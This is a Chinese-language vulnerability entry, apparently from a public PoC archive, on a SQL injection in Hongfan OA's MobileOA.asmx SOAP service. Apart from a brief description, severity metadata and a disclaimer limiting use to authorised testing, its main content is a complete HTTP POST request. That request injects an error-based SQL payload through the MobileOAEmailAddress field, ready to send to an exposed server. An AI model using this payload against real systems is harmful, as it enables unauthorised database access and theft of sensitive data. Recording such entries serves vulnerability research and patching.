---
title: 红帆OA MobileOAEmailAddress SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 红帆
product: 红帆OA
published: '2025-07-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9516.html
biupoc_url: https://poc.biu.life/ti/_sQFzmKAGx_cuvjEumgI4yC0PdLv2IW-jaFhnt3kSegXE9y6wDmgtJ8Xj8Jp5nSSsfc_9rw4O8VhIkK7Hyb82OeKdAXH2Nu5
references:
- https://ddpoc.com/DVB-2025-9516.html
- https://www.ddpoc.com/DVB-2025-9516.html
- https://www.gm7.org/archives/97060
- https://cn-sec.com/archives/4444068.html
---

# 红帆OA MobileOAEmailAddress SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_sQFzmKAGx_cuvjEumgI4yC0PdLv2IW-jaFhnt3kSegXE9y6wDmgtJ8Xj8Jp5nSSsfc_9rw4O8VhIkK7Hyb82OeKdAXH2Nu5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：红帆OA
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

红帆OA系统存在SQL注入漏洞，攻击者可以构造恶意sql语句并执行，获取数据库敏感信息以及权限。

## PoC

```http
POST /iOffice/prg/set/wss/MobileOA.asmx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.100 Safari/537.36
Content-Type: text/xml; charset=utf-8

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GeMrNewData xmlns="http://tempuri.org/">
      <MobileOAEmailAddress>' AND 5079 IN (SELECT (CHAR(113)+CHAR(122)+CHAR(98)+CHAR(113)+(SELECT (CASE WHEN (5079=5079) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(106)+CHAR(112)+CHAR(98)+CHAR(113)))-- eqJq</MobileOAEmailAddress>
    </GeMrNewData>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_红帆oa-mobileoaemailaddress-sql注入漏洞.http`](../../pocs/2025/2025_红帆oa-mobileoaemailaddress-sql注入漏洞.http)


## 参考链接

- https://ddpoc.com/DVB-2025-9516.html
- https://www.ddpoc.com/DVB-2025-9516.html
- https://www.gm7.org/archives/97060
- https://cn-sec.com/archives/4444068.html
